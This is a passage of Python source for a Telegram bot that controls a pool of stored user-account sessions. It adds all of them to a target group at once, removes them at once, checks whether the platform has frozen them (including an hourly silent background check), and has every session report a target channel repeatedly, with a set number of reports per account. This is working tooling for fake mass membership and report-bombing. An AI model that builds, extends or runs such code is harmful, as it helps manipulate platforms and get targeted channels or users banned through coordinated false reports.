                  "active_ids": [], "expired_ids": [], "error_ids": [], "checked_ids": []}
    finally:
        _unregister_task(uid, msg_id)

    if stopped:
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            "<h2>🚫 SESSION REFRESH STOPPED</h2>"
            "<p><i>The refresh operation was cancelled by user request.</i></p>",
            main_menu_kb(),
            "🚫 Session refresh was stopped.",
            main_menu_kb()
        )
        return

    final_html = (
        "<h1>⭐ SESSION REFRESH COMPLETE</h1>"
        "<p><i>All available session checks have finished.</i></p><hr/>"
        "<table bordered striped><tr><th>STATUS</th><th>COUNT</th><th>DETAILS</th></tr>"
        f"<tr><td>🟢 ACTIVE</td><td><b>{result['active']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>🔴 EXPIRED</td><td><b>{result['expired']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>🧊 FROZEN</td><td><b>{result.get('frozen', 0)}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>⚡ UNFROZEN</td><td><b>{result.get('newly_unfrozen', 0)}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>⚠️ ERRORS</td><td><b>{result['errors']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>🎁 CHECKED</td><td><b>{result['checked']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        "</table>"
        "<footer>🔐 Account numbers were kept private during verification</footer>"
    )

    ctx.application.bot_data[f"refresh:{chat_id}:{msg_id}"] = {
        "owner_id": uid,
        "active":          result.get("active_ids", []),
        "expired":         result.get("expired_ids", []),
        "frozen":          result.get("frozen_ids", []),
        "newly_unfrozen":  result.get("newly_unfrozen_ids", []),
        "errors":          result.get("error_ids", []),
        "checked":         result.get("checked_ids", []),
        "counts": {k: result.get(k, 0) for k in ("active", "expired", "frozen", "newly_unfrozen", "errors", "checked")},
    }
    # Update message WITHOUT stop button
    try:
        await edit_refresh_summary(ctx, chat_id, msg_id, result)
    except Exception as exc:
        logging.debug("Rich refresh summary unavailable; using fallback: %s", exc)
        final_text = (
            "⭐ SESSION REFRESH COMPLETE\n\n"
            f"🟢 ACTIVE: {result['active']}\n"
            f"🔴 EXPIRED: {result['expired']}\n"
            f"🧊 FROZEN: {result.get('frozen', 0)}\n"
            f"⚡ UNFROZEN: {result.get('newly_unfrozen', 0)}\n"
            f"⚠️ ERRORS: {result['errors']}\n"
            f"🎁 CHECKED: {result['checked']}"
        )
        try:
            await _edit_html_message(ctx, chat_id, msg_id, final_text, reply_markup=refresh_view_kb())
        except Exception:
            pass


# ── /refresh ────────────────────────────────────────────────────────────────
async def refresh_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await require_access(update, ctx):
        return

    uid = update.effective_user.id
    chat_id = update.effective_chat.id
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"

    # Send initial progress message with stop button placeholder
    initial_html = (
        "<h1>⭐ SESSION REFRESH</h1>"
        "<p><i>Verifying connected sessions…</i></p><hr/>"
        "<table bordered striped>"
        "<tr><th>STATUS</th><th>ACCOUNT</th><th>RESULT</th></tr>"
        "<tr><td>🔄</td><td colspan=\"2\">Preparing checks…</td></tr>"
        "</table>"
        "<footer>🔐 Account numbers are masked for privacy</footer>"
    )

    # Edit existing message if from callback, else send new
    if update.callback_query and update.callback_query.message:
        msg_id = update.callback_query.message.message_id
        payload = {
            "chat_id": chat_id,
            "message_id": msg_id,
            "rich_message": {"html": apply_custom_emojis(initial_html)},
            "reply_markup": stop_progress_kb(uid, msg_id).to_dict(),
        }
        try:
            timeout = aiohttp.ClientTimeout(total=15)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                async with session.post(api_base + "editMessageText", json=payload) as response:
                    result = await response.json(content_type=None)
                    if not response.ok or not result.get("ok"):
                        raise RuntimeError(result.get("description"))
        except Exception as exc:
            logging.warning("Could not set initial refresh message: %s", exc)
    else:
        # New message
        msg_id = await _rich_send_new(
            ctx, chat_id, initial_html,
            stop_progress_kb(uid, 0),  # temp placeholder, will update after we have msg_id
            fallback_text="🔄 SESSION REFRESH\nPreparing session checks…"
        )
        if msg_id:
            # Update with correct stop button
            payload = {
                "chat_id": chat_id,
                "message_id": msg_id,
                "reply_markup": stop_progress_kb(uid, msg_id).to_dict(),
            }
            try:
                timeout = aiohttp.ClientTimeout(total=10)
                async with aiohttp.ClientSession(timeout=timeout) as session:
                    await session.post(api_base + "editMessageReplyMarkup", json=payload)
            except Exception:
                pass

    if not msg_id:
        return

    # Fire background task
    cancel_event = asyncio.Event()
    task = asyncio.create_task(
        _run_refresh_task(ctx, chat_id, uid, msg_id, cancel_event)
    )
    _register_task(uid, msg_id, task, cancel_event)


# ── Background: Hourly auto-refresh ─────────────────────────────────────────
async def _background_hourly_refresh():
    """
    Runs every 1 hour in background silently.
    Checks active, frozen sessions — detects newly frozen and newly unfrozen.
    Does NOT notify any user; runs as a background daemon.
    """
    while True:
        try:
            await asyncio.sleep(3600)  # 1 hour
            logging.info("[BG-REFRESH] Starting hourly background session check…")
            result = await refresh_all_sessions()
            logging.info(
                "[BG-REFRESH] Done — active=%d expired=%d frozen=%d "
                "newly_unfrozen=%d errors=%d checked=%d",
                result["active"], result["expired"],
                result.get("frozen", 0), result.get("newly_unfrozen", 0),
                result["errors"], result["checked"],
            )
        except asyncio.CancelledError:
            break
        except Exception:
            logging.exception("[BG-REFRESH] Hourly background refresh failed")


# ── /checkfreezid ─────────────────────────────────────────────────────────────
async def checkfreezid_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Check all frozen sessions right now — detect recovery or still frozen."""
    if not await require_access(update, ctx):
        return

    uid = update.effective_user.id
    chat_id = update.effective_chat.id

    frozen_records = await get_frozen_sessions()
    if not frozen_records:
        await send_rich_message(
            update, ctx,
            "<h1>🧊 FROZEN SESSION CHECK</h1>"
            "<p><i>No frozen sessions found in the database.</i></p><hr/>"
            "<p>✅ All accounts are either active or expired.</p>"
            "<footer>🔐 Frozen accounts are detected automatically during refresh.</footer>",
            main_menu_kb()
        )
        return

    # Send initial progress
    initial_html = (
        "<h1>🧊 CHECKING FROZEN SESSIONS</h1>"
        f"<p><i>Checking {len(frozen_records)} frozen session(s)…</i></p><hr/>"
        "<table bordered striped>"
        "<tr><th>STATUS</th><th>ACCOUNT</th><th>RESULT</th></tr>"
        "<tr><td>🔄</td><td colspan=\"2\">Connecting to Telegram…</td></tr>"
        "</table>"
        "<footer>🔐 Checking if frozen accounts have recovered</footer>"
    )
    msg_id = await _rich_send_new(
        ctx, chat_id, initial_html, None,
        f"🧊 Checking {len(frozen_records)} frozen session(s)…"
    )
    if not msg_id:
        return

    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    progress_lines = []

    async def on_progress(index: int, total: int, phone: str, status: str):
        icon, label = {
            "active":  ("⚡", "UNFROZEN — RECOVERED"),
            "expired": ("🔴", "EXPIRED"),
            "frozen":  ("🧊", "STILL FROZEN"),
            "error":   ("⚠️", "CHECK ERROR"),
        }.get(status, ("ℹ️", status.upper()))
        phone_text = str(phone or "Unknown")
        masked = ("••••" + phone_text[-4:]) if len(phone_text) > 4 else phone_text
        progress_lines.append((icon, html.escape(masked), label))
        visible = progress_lines[-6:]
        rows = "".join(
            f"<tr><td>{ic}</td><td><code>{ph}</code></td><td><b>{lb}</b></td></tr>"
            for ic, ph, lb in visible
        )
        body = (
            f"<h1>🧊 CHECKING FROZEN SESSIONS</h1>"
            f"<p><i>Progress: {index}/{total}</i></p><hr/>"
            "<table bordered striped>"
            "<tr><th>STATUS</th><th>ACCOUNT</th><th>RESULT</th></tr>"
            f"{rows}"
            "</table>"
            "<footer>🔐 Accounts are masked for privacy</footer>"
        )
        payload = {
            "chat_id": chat_id,
            "message_id": msg_id,
            "rich_message": {"html": apply_custom_emojis(body)},
        }
        try:
            timeout = aiohttp.ClientTimeout(total=15)
            async with aiohttp.ClientSession(timeout=timeout) as s:
                async with s.post(api_base + "editMessageText", json=payload) as r:
                    await r.json(content_type=None)
        except Exception as exc:
            logging.warning("checkfreezid progress update failed: %s", exc)

    # Run check only on frozen records
    from session_manager import build_client, is_frozen_error, is_authentication_error, mark_active, mark_expired, mark_frozen as _mark_frozen
    unfrozen_count = 0
    still_frozen = 0
    expired_count = 0
    error_count = 0
    unfrozen_ids = []
    still_frozen_ids = []
    total = len(frozen_records)

    for index, item in enumerate(frozen_records, 1):
        phone = item.get("phone", "Unknown")
        client_type = item.get("client_type", "telethon")
        status = "error"
        client = None
        try:
            client = await build_client(item)
            if client_type == "pyrogram":
                await client.start()
                me = await client.get_me()
                authorized = me is not None
                await client.stop()
                client = None
            else:
                await client.connect()
                authorized = await client.is_user_authorized()
                await client.disconnect()
                client = None

            if authorized:
                await mark_active(phone)
                unfrozen_count += 1
                unfrozen_ids.append(phone)
                status = "active"
            else:
                await mark_expired(phone)
                expired_count += 1
                status = "expired"
        except Exception as exc:
            if is_frozen_error(exc):
                # Still frozen
                still_frozen += 1
                still_frozen_ids.append(phone)
                status = "frozen"
            elif is_authentication_error(exc):
                await mark_expired(phone)
                expired_count += 1
                status = "expired"
            else:
                error_count += 1
                status = "error"
            if client:
                try:
                    if client_type == "pyrogram":
                        await client.stop()
                    else:
                        await client.disconnect()
                except Exception:
                    pass
        await on_progress(index, total, phone, status)

    # Final summary
    final_html = (
        "<h1>🧊 FROZEN SESSION CHECK COMPLETE</h1>"
        "<p><i>All frozen sessions have been checked.</i></p><hr/>"
        "<table bordered striped>"
        "<tr><th>STATUS</th><th>COUNT</th></tr>"
        f"<tr><td>⚡ Recovered (Unfrozen)</td><td><b>{unfrozen_count}</b></td></tr>"
        f"<tr><td>🧊 Still Frozen</td><td><b>{still_frozen}</b></td></tr>"
        f"<tr><td>🔴 Expired</td><td><b>{expired_count}</b></td></tr>"
        f"<tr><td>⚠️ Errors</td><td><b>{error_count}</b></td></tr>"
        f"<tr><td>📦 Total Checked</td><td><b>{total}</b></td></tr>"
        "</table>"
        "<footer>🔐 Recovered accounts have been moved back to active list</footer>"
    )
    payload = {
        "chat_id": chat_id,
        "message_id": msg_id,
        "rich_message": {"html": apply_custom_emojis(final_html)},
        "reply_markup": main_menu_kb().to_dict(),
    }
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as s:
            async with s.post(api_base + "editMessageText", json=payload) as r:
                data = await r.json(content_type=None)
                if not r.ok or not data.get("ok"):
                    raise RuntimeError(data.get("description", "edit failed"))
    except Exception as exc:
        logging.warning("checkfreezid final summary failed: %s", exc)
        fallback = (
            f"🧊 <b>FROZEN CHECK COMPLETE</b>\n\n"
            f"⚡ Recovered: <b>{unfrozen_count}</b>\n"
            f"🧊 Still Frozen: <b>{still_frozen}</b>\n"
            f"🔴 Expired: <b>{expired_count}</b>\n"
            f"⚠️ Errors: <b>{error_count}</b>\n"
            f"📦 Total: <b>{total}</b>"
        )
        await _send_html_message(ctx, chat_id, fallback, reply_markup=main_menu_kb())


# ── Background task: Join ────────────────────────────────────────────────
async def _run_join_task(
    ctx: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    uid: int,
    msg_id: int,
    target: str,
    sessions: list,
    cancel_event: asyncio.Event,
    target_info: dict = None,
):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    total = len(sessions)
    last = {"t": 0}
    stopped = False

    info = target_info or {}
    _info_table_jn = _target_info_table(info, target)

    async def cb(r):
        if cancel_event.is_set():
            raise asyncio.CancelledError("User requested stop")
        now = time.time()
        done = r["joined"] + r["already"] + r.get("request_sent", 0) + r["failed"]
        if now - last["t"] >= 1 or done >= total:
            last["t"] = now
            progress_html = (
                "<h1>👥 JOIN IN PROGRESS</h1><hr/>"
                "<h2>🎯 Target Info</h2>"
                + _info_table_jn
                + "<h2>📊 Progress</h2>"
                "<table bordered striped>"
                "<tr><th>RESULT</th><th>COUNT</th></tr>"
                f"<tr><td>✅ Joined</td><td><b>{r['joined']}</b></td></tr>"
                f"<tr><td>🔄 Already Member</td><td><b>{r['already']}</b></td></tr>"
                f"<tr><td>📨 Request Sent</td><td><b>{r.get('request_sent', 0)}</b></td></tr>"
                f"<tr><td>❌ Failed</td><td><b>{r['failed']}</b></td></tr>"
                f"<tr><td>📊 Done</td><td><b>{done} / {total}</b></td></tr>"
                "</table>"
                "<footer>⏳ Join operation is running…</footer>"
            )
            payload = {
                "chat_id": chat_id,
                "message_id": msg_id,
                "rich_message": {"html": apply_custom_emojis(progress_html)},
                "reply_markup": stop_progress_kb(uid, msg_id).to_dict(),
            }
            try:
                timeout = aiohttp.ClientTimeout(total=15)
                async with aiohttp.ClientSession(timeout=timeout) as session:
                    async with session.post(api_base + "editMessageText", json=payload) as response:
                        result = await response.json(content_type=None)
                        if not response.ok or not result.get("ok"):
                            raise RuntimeError(result.get("description"))
            except Exception as exc:
                logging.warning("Join progress update failed: %s", exc)

    try:
        _join_actual_target = target_info.get("join_target") or target if target_info else target
        join_result = await mass_join(sessions, _join_actual_target, progress_cb=cb)
    except asyncio.CancelledError:
        stopped = True
        join_result = {"joined": 0, "already": 0, "request_sent": 0, "failed": 0, "joined_ids": [], "already_ids": [], "request_sent_ids": [], "failed_ids_arr": []}
    finally:
        _unregister_task(uid, msg_id)

    if stopped:
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            "<h2>🚫 JOIN STOPPED</h2><p>The join operation was cancelled.</p>",
            main_menu_kb(), "🚫 Join stopped.", main_menu_kb()
        )
        return

    all_phones = [s.get("phone", "?") for s in sessions]
    ctx.application.bot_data[f"join:{chat_id}:{msg_id}"] = {
        "owner_id": uid, "target": target, "total": total,
        "counts": {k: join_result[k] for k in ("joined", "already", "request_sent", "failed")},
        "joined": join_result.get("joined_ids", []),
        "already": join_result.get("already_ids", []),
        "request_sent": join_result.get("request_sent_ids", []),
        "failed": join_result.get("failed_ids_arr", []),
        "total_list": all_phones,
        "target_info": target_info or {},
    }
    info = target_info or {}
    entity_name_fin = html.escape(str(info.get("name") or target))

    try:
        await edit_join_summary(ctx, chat_id, msg_id, join_result, total, target, target_info)
    except Exception as exc:
        logging.debug("Rich join summary unavailable; using fallback: %s", exc)
        rich_done = (
            "<h1>✅ JOIN COMPLETE</h1><hr/>"
            "<h2>🎯 Target Info</h2>"
            + _info_table_jn
            + "<h2>📊 Results</h2>"
            "<table bordered striped>"
            "<tr><th>RESULT</th><th>COUNT</th></tr>"
            f"<tr><td>✅ Joined</td><td><b>{join_result['joined']}</b></td></tr>"
            f"<tr><td>🔄 Already Member</td><td><b>{join_result['already']}</b></td></tr>"
            f"<tr><td>📨 Request Sent</td><td><b>{join_result.get('request_sent', 0)}</b></td></tr>"
            f"<tr><td>❌ Failed</td><td><b>{join_result['failed']}</b></td></tr>"
            f"<tr><td>👥 Total Accounts</td><td><b>{total}</b></td></tr>"
            "</table><footer>Join operation finished.</footer>"
        )
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            rich_done, main_menu_kb(),
            f"✅ Join done | 📦 {total} | ✅ {join_result['joined']} | ❌ {join_result['failed']}",
            main_menu_kb()
        )


# ── /join ────────────────────────────────────────────────────────────────
async def join_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await require_access(update, ctx):
        return
    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h1>👥 JOIN CHAT</h1>"
            "<p><i>Join a group or channel with your authorized connected accounts.</i></p><hr/>"
            "<h2>🎯 SUPPORTED TARGET FORMATS</h2>"
            "<table bordered striped>"
            "<tr><th>TYPE</th><th>FORMAT</th></tr>"
            "<tr><td>Username</td><td><code>@groupusername</code></td></tr>"
            "<tr><td>Public link</td><td><code>https://t.me/groupusername</code></td></tr>"
            "<tr><td>Invite link</td><td><code>https://t.me/+INVITE_CODE</code></td></tr>"
            "<tr><td>Chat ID</td><td><code>-1001234567890</code></td></tr>"
            "</table>"
            "<h3>⌨️ EXAMPLES</h3>"
            "<p><code>/join @groupusername</code></p>"
            "<p><code>/join https://t.me/+ABC123</code></p>"
            "<p><code>/join -1001234567890</code></p>"
            "<footer>Use only accounts you own or are explicitly authorized to manage.</footer>",
            main_menu_kb()
        )
        return

    target = ctx.args[0]
    uid = update.effective_user.id
    chat_id = update.effective_chat.id

    # Validate the link/target first
    await send_rich_message(
        update, ctx,
        "<h2>🔎 VALIDATING TARGET…</h2>"
        "<p>Checking the target link, please wait…</p>",
    )
    sessions = await get_all_sessions()
    info = await _resolve_target_info(ctx.bot, target, sessions)

    if not info["valid"]:
        await send_rich_message(
            update, ctx,
            "<h1>❌ INVALID OR EXPIRED LINK</h1><hr/>"
            "<table bordered striped>"
            f"<tr><td>🎯 Target</td><td><code>{html.escape(target)}</code></td></tr>"
            "<tr><td>❌ Status</td><td><b>Link expired or invalid</b></td></tr>"
            "</table>"
            "<p>Please check the link and try again with a valid invite or public link.</p>",
            main_menu_kb()
        )
        return

    if not sessions:
        await send_rich_message(
            update, ctx,
            "<h2>❌ NO ACTIVE SESSIONS</h2>"
            "<p>Add accounts first before using the join command.</p>",
            main_menu_kb()
        )
        return

    entity_name = html.escape(str(info.get("name") or target))

    total = len(sessions)
    join_initial_rich = (
        "<h1>👥 JOIN IN PROGRESS</h1><hr/>"
        "<h2>🎯 Target Info</h2>"
        + _target_info_table(info, target)
        + "<h2>📊 Progress</h2>"
        "<table bordered striped>"
        "<tr><th>RESULT</th><th>COUNT</th></tr>"
        "<tr><td>✅ Joined</td><td><b>0</b></td></tr>"
        "<tr><td>🔄 Already Member</td><td><b>0</b></td></tr>"
        "<tr><td>📨 Request Sent</td><td><b>0</b></td></tr>"
        "<tr><td>❌ Failed</td><td><b>0</b></td></tr>"
        f"<tr><td>📊 Done</td><td><b>0 / {total}</b></td></tr>"
        "</table>"
        "<footer>⏳ Join operation is running…</footer>"
    )
    msg_id = await _rich_send_new(
        ctx, chat_id, join_initial_rich,
        stop_progress_kb(uid, 0),
        f"⏳ Joining {html.escape(entity_name)}…"
    )
    if msg_id:
        api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
        payload = {"chat_id": chat_id, "message_id": msg_id,
                   "reply_markup": stop_progress_kb(uid, msg_id).to_dict()}
        try:
            timeout = aiohttp.ClientTimeout(total=10)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                await session.post(api_base + "editMessageReplyMarkup", json=payload)
        except Exception:
            pass

    cancel_event = asyncio.Event()
    task = asyncio.create_task(
        _run_join_task(ctx, chat_id, uid, msg_id, target, sessions, cancel_event, info)
    )
    _register_task(uid, msg_id, task, cancel_event)


# ── Background task: Leave ────────────────────────────────────────────────
async def _run_leave_task(
    ctx: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    uid: int,
    msg_id: int,
    target: str,
    sessions: list,
    cancel_event: asyncio.Event,
    target_info: dict = None,
):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    total = len(sessions)
    last = {"t": 0}
    stopped = False

    info = target_info or {}
    entity_name_lv = html.escape(str(info.get("name") or target))
    _info_table_lv = _target_info_table(info, target)

    async def cb(r):
        if cancel_event.is_set():
            raise asyncio.CancelledError("User requested stop")
        now = time.time()
        done = r["leaved"] + r["no_member"] + r["failed"]
        if now - last["t"] >= 1 or done >= total:
            last["t"] = now
            progress_html = (
                "<h1>🚪 LEAVE IN PROGRESS</h1><hr/>"
                "<h2>🎯 Target Info</h2>"
                + _info_table_lv
                + "<h2>📊 Progress</h2>"
                "<table bordered striped>"
                "<tr><th>RESULT</th><th>COUNT</th></tr>"
                f"<tr><td>🟢 Leaved</td><td><b>{r['leaved']}</b></td></tr>"
                f"<tr><td>🟡 No Member</td><td><b>{r['no_member']}</b></td></tr>"
                f"<tr><td>🔴 Failed</td><td><b>{r['failed']}</b></td></tr>"
                f"<tr><td>📊 Done</td><td><b>{done} / {total}</b></td></tr>"
                "</table>"
                "<footer>⏳ Leave operation is running…</footer>"
            )
            payload = {
                "chat_id": chat_id,
                "message_id": msg_id,
                "rich_message": {"html": apply_custom_emojis(progress_html)},
                "reply_markup": stop_progress_kb(uid, msg_id).to_dict(),
            }
            try:
                timeout = aiohttp.ClientTimeout(total=15)
                async with aiohttp.ClientSession(timeout=timeout) as session:
                    async with session.post(api_base + "editMessageText", json=payload) as response:
                        result = await response.json(content_type=None)
                        if not response.ok or not result.get("ok"):
                            raise RuntimeError(result.get("description"))
            except Exception as exc:
                logging.warning("Leave progress update failed: %s", exc)

    try:
        _leave_actual_target = target_info.get("join_target") or target if target_info else target
        leave_result = await mass_leave(sessions, _leave_actual_target, progress_cb=cb)
    except asyncio.CancelledError:
        stopped = True
        leave_result = {"leaved": 0, "no_member": 0, "failed": 0, "leaved_ids": [], "no_member_ids": [], "failed_ids": []}
    finally:
        _unregister_task(uid, msg_id)

    if stopped:
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            "<h2>🚫 LEAVE STOPPED</h2><p>The leave operation was cancelled.</p>",
            main_menu_kb(), "🚫 Leave stopped.", main_menu_kb()
        )
        return

    all_phones = [s.get("phone", "?") for s in sessions]
    ctx.application.bot_data[f"leave:{chat_id}:{msg_id}"] = {
        "owner_id": uid, "target": target, "total": total,
        "counts": {k: leave_result[k] for k in ("leaved", "no_member", "failed")},
        "leaved": leave_result.get("leaved_ids", []),
        "no_member": leave_result.get("no_member_ids", []),
        "failed": leave_result.get("failed_ids", []),
        "total_list": all_phones,
        "target_info": target_info or {},
    }
    try:
        await edit_leave_summary(ctx, chat_id, msg_id, leave_result, total, target, target_info)
    except Exception as exc:
        logging.debug("Rich leave summary unavailable; using fallback: %s", exc)
        rich_done = (
            "<h1>🚪 LEAVE COMPLETE</h1><hr/>"
            "<h2>🎯 Target Info</h2>"
            + _info_table_lv
            + "<h2>📊 Results</h2>"
            "<table bordered striped>"
            "<tr><th>RESULT</th><th>COUNT</th></tr>"
            f"<tr><td>🟢 Leaved</td><td><b>{leave_result['leaved']}</b></td></tr>"
            f"<tr><td>🟡 No Member</td><td><b>{leave_result['no_member']}</b></td></tr>"
            f"<tr><td>🔴 Failed</td><td><b>{leave_result['failed']}</b></td></tr>"
            f"<tr><td>📦 Total Accounts</td><td><b>{total}</b></td></tr>"
            "</table><footer>Leave operation finished.</footer>"
        )
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            rich_done, main_menu_kb(),
            f"🚪 Leave done | 📦 {total} | 🟢 {leave_result['leaved']} | 🔴 {leave_result['failed']}",
            main_menu_kb()
        )


# ── /leave ────────────────────────────────────────────────────────────────
async def leave_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await require_access(update, ctx):
        return
    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h2>🚪 LEAVE CHAT</h2>"
            "<p>Leave a group or channel with all authorized accounts.</p><hr/>"
            "<h3>🎯 Supported Target Formats</h3>"
            "<table bordered striped>"
            "<tr><th>TYPE</th><th>FORMAT</th></tr>"
            "<tr><td>Username</td><td><code>@groupusername</code></td></tr>"
            "<tr><td>Public link</td><td><code>https://t.me/groupusername</code></td></tr>"
            "<tr><td>Invite link</td><td><code>https://t.me/+INVITE_CODE</code></td></tr>"
            "<tr><td>Chat ID</td><td><code>-1001234567890</code></td></tr>"
            "</table>"
            "<p>Examples:</p>"
            "<p><code>/leave @groupusername</code></p>"
            "<p><code>/leave https://t.me/+ABC123</code></p>"
            "<p><code>/leave -1001234567890</code></p>",
            main_menu_kb()
        )
        return

    target = ctx.args[0]
    uid = update.effective_user.id
    chat_id = update.effective_chat.id

    # Validate the link/target first
    await send_rich_message(
        update, ctx,
        "<h2>🔎 VALIDATING TARGET…</h2>"
        "<p>Checking the target link, please wait…</p>",
    )
    sessions = await get_all_sessions()
    info = await _resolve_target_info(ctx.bot, target, sessions)

    if not info["valid"]:
        await send_rich_message(
            update, ctx,
            "<h1>❌ INVALID OR EXPIRED LINK</h1><hr/>"
            "<table bordered striped>"
            f"<tr><td>🎯 Target</td><td><code>{html.escape(target)}</code></td></tr>"
            "<tr><td>❌ Status</td><td><b>Link expired or invalid</b></td></tr>"
            "</table>"
            "<p>Please check the link and try again with a valid invite or public link.</p>",
            main_menu_kb()
        )
        return

    if not sessions:
        await send_rich_message(
            update, ctx,
            "<h2>❌ NO ACTIVE SESSIONS</h2>"
            "<p>Add accounts first before using the leave command.</p>",
            main_menu_kb()
        )
        return

    entity_name = html.escape(str(info.get("name") or target))

    total = len(sessions)
    leave_initial_rich = (
        "<h1>🚪 LEAVE IN PROGRESS</h1><hr/>"
        "<h2>🎯 Target Info</h2>"
        + _target_info_table(info, target)
        + "<h2>📊 Progress</h2>"
        "<table bordered striped>"
        "<tr><th>RESULT</th><th>COUNT</th></tr>"
        "<tr><td>🟢 Leaved</td><td><b>0</b></td></tr>"
        "<tr><td>🟡 No Member</td><td><b>0</b></td></tr>"
        "<tr><td>🔴 Failed</td><td><b>0</b></td></tr>"
        f"<tr><td>📊 Done</td><td><b>0 / {total}</b></td></tr>"
        "</table>"
        "<footer>⏳ Leave operation is running…</footer>"
    )
    msg_id = await _rich_send_new(
        ctx, chat_id, leave_initial_rich,
        stop_progress_kb(uid, 0),
        f"⏳ Leaving {html.escape(entity_name)}…"
    )
    if msg_id:
        api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
        payload = {"chat_id": chat_id, "message_id": msg_id,
                   "reply_markup": stop_progress_kb(uid, msg_id).to_dict()}
        try:
            timeout = aiohttp.ClientTimeout(total=10)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                await session.post(api_base + "editMessageReplyMarkup", json=payload)
        except Exception:
            pass

    cancel_event = asyncio.Event()
    task = asyncio.create_task(
        _run_leave_task(ctx, chat_id, uid, msg_id, target, sessions, cancel_event, info)
    )
    _register_task(uid, msg_id, task, cancel_event)


# ── Background task: Report ────────────────────────────────────────────────
async def _run_report_task(
    ctx: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    uid: int,
    msg_id: int,
    sessions: list,
    target: str,
    reason: str,
    count: int,
    report_message: str,
    cancel_event: asyncio.Event,
    target_info: dict = None,
):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    total_ids = len(sessions)
    total_expected = total_ids * count
    last = {"t": 0}
    stopped = False
    info = target_info or {}
    _info_table_rp = _target_info_table(info, target)

    async def cb(r):
        if cancel_event.is_set():
            raise asyncio.CancelledError("User requested stop")
        now = time.time()
        done = r["success"] + r["failed"] + r["expired"]
        if now - last["t"] >= 1 or done >= total_expected:
            last["t"] = now
            progress_html = (
                "<h1>📡 REPORTING IN PROGRESS</h1><hr/>"
                "<h2>🎯 Target Info</h2>"
                + _info_table_rp
                + "<h2>📊 Progress</h2>"
                "<table bordered striped>"
                "<tr><th>RESULT</th><th>COUNT</th></tr>"
                f"<tr><td>✅ Success</td><td><b>{r['success']}</b></td></tr>"
                f"<tr><td>❌ Failed</td><td><b>{r['failed']}</b></td></tr>"
                f"<tr><td>🔴 Expired</td><td><b>{r['expired']}</b></td></tr>"
                f"<tr><td>📊 Done</td><td><b>{done} / {total_expected}</b></td></tr>"
                "</table>"
                "<footer>⏳ Report operation is running…</footer>"
            )
            payload = {
                "chat_id": chat_id,
                "message_id": msg_id,
                "rich_message": {"html": apply_custom_emojis(progress_html)},
                "reply_markup": stop_progress_kb(uid, msg_id).to_dict(),
            }
            try:
                timeout = aiohttp.ClientTimeout(total=15)
                async with aiohttp.ClientSession(timeout=timeout) as session:
                    async with session.post(api_base + "editMessageText", json=payload) as response:
                        result = await response.json(content_type=None)
                        if not response.ok or not result.get("ok"):
                            raise RuntimeError(result.get("description"))
            except Exception as exc:
                logging.warning("Report progress update failed: %s", exc)

    try:
        result = await mass_report(
            sessions, target, reason, count, report_message, progress_cb=cb
        )
    except asyncio.CancelledError:
        stopped = True
        result = {"success": 0, "failed": 0, "expired": 0, "errors": [],
                  "success_ids": [], "failed_ids_arr": [], "expired_ids_arr": []}
    finally:
        _unregister_task(uid, msg_id)

    if stopped:
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            "<h2>🚫 REPORT STOPPED</h2><p>The report operation was cancelled.</p>",
            main_menu_kb(), "🚫 Report stopped.", main_menu_kb()
        )
        return

    all_phones = [s.get("phone", "?") for s in sessions]
    ctx.application.bot_data[f"report:{chat_id}:{msg_id}"] = {
        "owner_id": uid, "target": target, "count": count, "total_ids": total_ids,
        "counts": {k: result[k] for k in ("success", "failed", "expired")},
        "success": result.get("success_ids", []),
        "failed": result.get("failed_ids_arr", []),
        "expired": result.get("expired_ids_arr", []),
        "total_list": all_phones,
        "target_info": target_info or {},
    }
    try:
        await edit_report_summary(ctx, chat_id, msg_id, result, target, total_ids, count, target_info)
    except Exception as exc:
        logging.debug("Rich report summary unavailable; using fallback: %s", exc)
        rich_done = (
            "<h1>📊 REPORT COMPLETE</h1><hr/>"
            "<h2>🎯 Target Info</h2>"
            + _info_table_rp
            + "<h2>📊 Results</h2>"
            "<table bordered striped><tr><th>RESULT</th><th>COUNT</th></tr>"
            f"<tr><td>✅ Success</td><td><b>{result['success']}</b></td></tr>"
            f"<tr><td>❌ Failed</td><td><b>{result['failed']}</b></td></tr>"
            f"<tr><td>🔴 Expired</td><td><b>{result['expired']}</b></td></tr>"
            f"<tr><td>👥 Total IDs</td><td><b>{total_ids}</b></td></tr>"
            f"<tr><td>📊 Total Reports</td><td><b>{total_ids * count}</b></td></tr></table>"
            "<footer>Report session complete.</footer>"
        )
        await _rich_edit_by_id(
            ctx, chat_id, msg_id,
            rich_done, main_menu_kb(),
            f"📊 Report done | ✅ {result['success']} | ❌ {result['failed']}",
            main_menu_kb()
        )


# ── Link/target resolve helper (for /join, /leave, /report) ─────────────────
class _PyroEntity:
    """
